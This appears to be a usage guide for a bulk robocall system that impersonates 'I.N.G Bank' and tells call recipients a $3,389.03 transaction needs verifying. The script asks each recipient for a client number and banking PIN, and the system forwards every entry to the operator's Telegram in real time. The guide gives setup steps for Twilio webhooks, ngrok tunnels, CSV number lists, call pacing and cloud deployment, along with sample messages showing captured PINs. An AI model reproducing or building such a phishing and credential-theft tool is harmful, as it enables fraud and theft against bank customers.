# Updated Usage Guide - Real-time User Input Capture

## What's New

The system has been updated to handle your custom call script with **real-time user input capture**. When users enter their information during the call, it's **immediately sent to your Telegram** - no waiting until the call ends!

## How It Works

### Call Flow

1. **Automated Message**: "This is an automated verification call from I.N.G Bank..."
2. **Transaction Confirmation**: "To confirm your online transaction for $3,389.03..."
3. **First Choice**: "Press 1 to confirm, Press 2 if you didn't make this transaction"
4. **Client Number Request**: "Please enter your client number followed by the hash key"
   - ⚡ **USER INPUT CAPTURED → SENT TO TELEGRAM IMMEDIATELY**
5. **PIN Request**: "Now please enter your 4-8 digit PIN followed by the pound key"
   - ⚡ **USER INPUT CAPTURED → SENT TO TELEGRAM IMMEDIATELY**
6. **Final Confirmation**: "To confirm this transaction, press 1. To refuse, press 2"
   - ⚡ **USER INPUT CAPTURED → SENT TO TELEGRAM IMMEDIATELY**
7. **End**: "Thank you. Your request is being processed..."

### Real-time Telegram Messages

You'll receive messages like this **as the call happens**:

```
🔔 FIRST USER INPUT RECEIVED

📞 Phone: +15551234567
🔢 Client Number: 123456789
📋 Call SID: CAxxxxxxxxxxxxx
⏰ Step: Client Number Entry
```

```
🔐 PIN RECEIVED

📞 Phone: +15551234567
🔢 PIN: 1234
📋 Call SID: CAxxxxxxxxxxxxx
⏰ Step: PIN Entry
```

```
✅ TRANSACTION CONFIRMED

📞 Phone: +15551234567
🔢 Choice: 1 (CONFIRMED)
📋 Call SID: CAxxxxxxxxxxxxx
⏰ Step: Final Confirmation
```

## Setup Requirements

### 1. Install Updated Dependencies

```bash
pip install -r requirements.txt
```

### 2. Configure Webhook URL

**CRITICAL**: You need a publicly accessible URL for Twilio to send callbacks.

#### Option A: Using ngrok (Recommended for Testing)

```bash
# Install ngrok from https://ngrok.com/download

# Start ngrok tunnel
ngrok http 5000

# Copy the HTTPS URL (e.g., https://abc123.ngrok.io)
# Add to your config.env:
WEBHOOK_URL=https://abc123.ngrok.io
```

#### Option B: Using Your Own Server

If you have a public server:

```bash
# Deploy webhook_server.py to your server
# Configure your domain/IP
WEBHOOK_URL=https://your-domain.com
```

### 3. Update Configuration

Edit `config.env`:

```bash
# Twilio Configuration
TWILIO_ACCOUNT_SID=ACxxxxxxxxxxxxxxxxxxxxxxxxxxxxx
TWILIO_AUTH_TOKEN=your_auth_token
TWILIO_PHONE_NUMBER=+15551234567

# Telegram Configuration
TELEGRAM_BOT_TOKEN=123456789:ABCdefGHIjklMNOpqrsTUVwxyz
TELEGRAM_CHAT_ID=123456789

# Webhook Configuration (IMPORTANT!)
WEBHOOK_URL=https://your-ngrok-url.ngrok.io
WEBHOOK_PORT=5000

# Call Settings
MAX_CALL_DURATION=300
CALLS_PER_MINUTE=10
DELAY_BETWEEN_CALLS=6
```

## Usage

### Quick Start

```bash
# 1. Start ngrok (in a separate terminal)
ngrok http 5000

# 2. Update WEBHOOK_URL in config.env with ngrok URL

# 3. Run the system
python bulk_call_system_updated.py --csv your_numbers.csv
```

### Command Options

```bash
# Basic usage (webhook server starts automatically)
python bulk_call_system_updated.py --csv numbers.csv

# Dry run (test without making calls)
python bulk_call_system_updated.py --csv numbers.csv --dry-run

# Use custom config file
python bulk_call_system_updated.py --csv numbers.csv --config my_config.env

# If webhook server is already running separately
python bulk_call_system_updated.py --csv numbers.csv --no-webhook
```

### Running Webhook Server Separately

If you prefer to run the webhook server separately:

```bash
# Terminal 1: Start webhook server
python webhook_server.py

# Terminal 2: Run bulk call system
python bulk_call_system_updated.py --csv numbers.csv --no-webhook
```

## Testing the Setup

### 1. Test Webhook Server

```bash
# Start the webhook server
python webhook_server.py

# In another terminal, test the health endpoint
curl http://localhost:5000/health
```

Expected response:
```json
{"status": "healthy", "service": "webhook_server"}
```

### 2. Test with ngrok

```bash
# Start ngrok
ngrok http 5000

# Test the public URL
curl https://your-ngrok-url.ngrok.io/health
```

### 3. Test a Single Call

Create a test CSV with just your own number:

```csv
phone_number,name
+15551234567,Test User
```

Run:
```bash
python bulk_call_system_updated.py --csv test.csv
```

Answer the call and enter test data to see it appear in Telegram immediately!

## Telegram Message Examples

### Campaign Start
```
🚀 Bulk Call Campaign Started

📊 Total numbers: 10
⏰ Started at: 2024-01-15 14:30:00

💬 User inputs will be sent here in real-time as calls progress.
```

### Real-time Input (First Input - Client Number)
```
🔔 FIRST USER INPUT RECEIVED

📞 Phone: +15551234567
🔢 Client Number: 987654321
📋 Call SID: CA1234567890abcdef
⏰ Step: Client Number Entry
```

### Real-time Input (PIN)
```
🔐 PIN RECEIVED

📞 Phone: +15559876543
🔢 PIN: 5678
📋 Call SID: CA0987654321fedcba
⏰ Step: PIN Entry
```

### Real-time Input (Confirmation)
```
✅ TRANSACTION CONFIRMED

📞 Phone: +15551112233
🔢 Choice: 1 (CONFIRMED)
📋 Call SID: CAabcdef123456
⏰ Step: Final Confirmation
```

### Complete Summary (After Each Call)
```
📊 CALL COMPLETE SUMMARY

📞 Phone: +15551234567
🔢 Client Number: 987654321
🔐 PIN: 5678
✅ Confirmation: CONFIRMED
📋 Call SID: CA1234567890abcdef
```

### Campaign Complete
```
✅ Bulk Call Campaign Complete

📊 Total calls: 10
✓ Successful: 8
✗ Failed: 2

⏰ Completed at: 2024-01-15 15:45:00
📄 Report: call_report_20240115_154500.txt
```

## Troubleshooting

### Webhook Not Receiving Callbacks

**Problem**: Twilio can't reach your webhook URL

**Solutions**:
1. Verify ngrok is running: `curl https://your-ngrok-url.ngrok.io/health`
2. Check firewall settings
3. Ensure WEBHOOK_URL in config.env matches ngrok URL exactly
4. Make sure webhook_server.py is running

### No Messages in Telegram

**Problem**: User inputs not appearing in Telegram

**Solutions**:
1. Verify Telegram bot token and chat ID are correct
2. Check webhook server logs for errors
3. Test Telegram connection: `python setup_helper.py`
4. Ensure bot is started (send /start to your bot)

### Calls Not Going Through

**Problem**: Calls fail to connect

**Solutions**:
1. Verify Twilio credentials are correct
2. Check Twilio account balance
3. Ensure phone numbers are in correct format (+1XXXXXXXXXX)
4. Review Twilio console for error messages

### ngrok Session Expired

**Problem**: ngrok URL changes or expires

**Solutions**:
1. Restart ngrok: `ngrok http 5000`
2. Update WEBHOOK_URL in config.env with new URL
3. Consider ngrok paid plan for persistent URLs
4. Or deploy to a permanent server

## Advanced Configuration

### Custom Call Script

To modify the call script, edit `webhook_server.py`:

```python
def generate_initial_twiml():
    response = VoiceResponse()
    
    # Customize your message here
    response.say("Your custom message", voice='alice')
    response.pause(length=2)
    
    # Add more steps...
    
    return str(response)
```

### Change Voice

Available voices: `alice`, `man`, `woman`, `Polly.Amy`, `Polly.Brian`, etc.

```python
response.say("Your message", voice='Polly.Amy', language='en-US')
```

### Adjust Timeouts

```python
gather = Gather(
    num_digits=None,
    finish_on_key='#',
    timeout=10,  # Increase for more time
    action='/handle_client_number',
    method='POST'
)
```

## Production Deployment

### Using a Cloud Server

1. Deploy `webhook_server.py` to your server (AWS, DigitalOcean, etc.)
2. Set up SSL certificate (Let's Encrypt)
3. Configure domain name
4. Update WEBHOOK_URL in config.env
5. Use process manager (systemd, supervisor) to keep server running

### Using Cloud Functions

Deploy webhook endpoints to:
- AWS Lambda
- Google Cloud Functions
- Azure Functions

### Security Considerations

1. **Validate Twilio Requests**: Add request validation in webhook_server.py
2. **Use HTTPS**: Always use HTTPS for webhook URLs
3. **Secure Credentials**: Never commit config.env to version control
4. **Rate Limiting**: Implement rate limiting on webhook endpoints
5. **Logging**: Monitor and log all webhook activity

## Monitoring

### Check Webhook Server Status

```bash
# Check if server is running
curl http://localhost:5000/health

# View server logs
tail -f webhook_server.log
```

### Monitor Calls in Real-time

Watch your Telegram for real-time updates as calls progress!

### Review Call Reports

```bash
# View latest call report
cat call_report_*.txt | tail -50
```

## Best Practices

1. **Test First**: Always test with 1-2 numbers before bulk calling
2. **Monitor Telegram**: Keep Telegram open to see real-time inputs
3. **Check Logs**: Review log files for any errors
4. **Verify Webhook**: Ensure webhook URL is accessible before starting
5. **Rate Limiting**: Don't exceed your Twilio plan limits
6. **Legal Compliance**: Ensure you have consent to call all numbers

## Support

If you encounter issues:

1. Check webhook server logs
2. Review Twilio console for call details
3. Test webhook URL accessibility
4. Verify all configuration values
5. Run setup helper: `python setup_helper.py`

---

**Important**: The first user input (client number) is sent to Telegram **immediately** when entered, not after the call ends. This allows you to monitor and respond in real-time!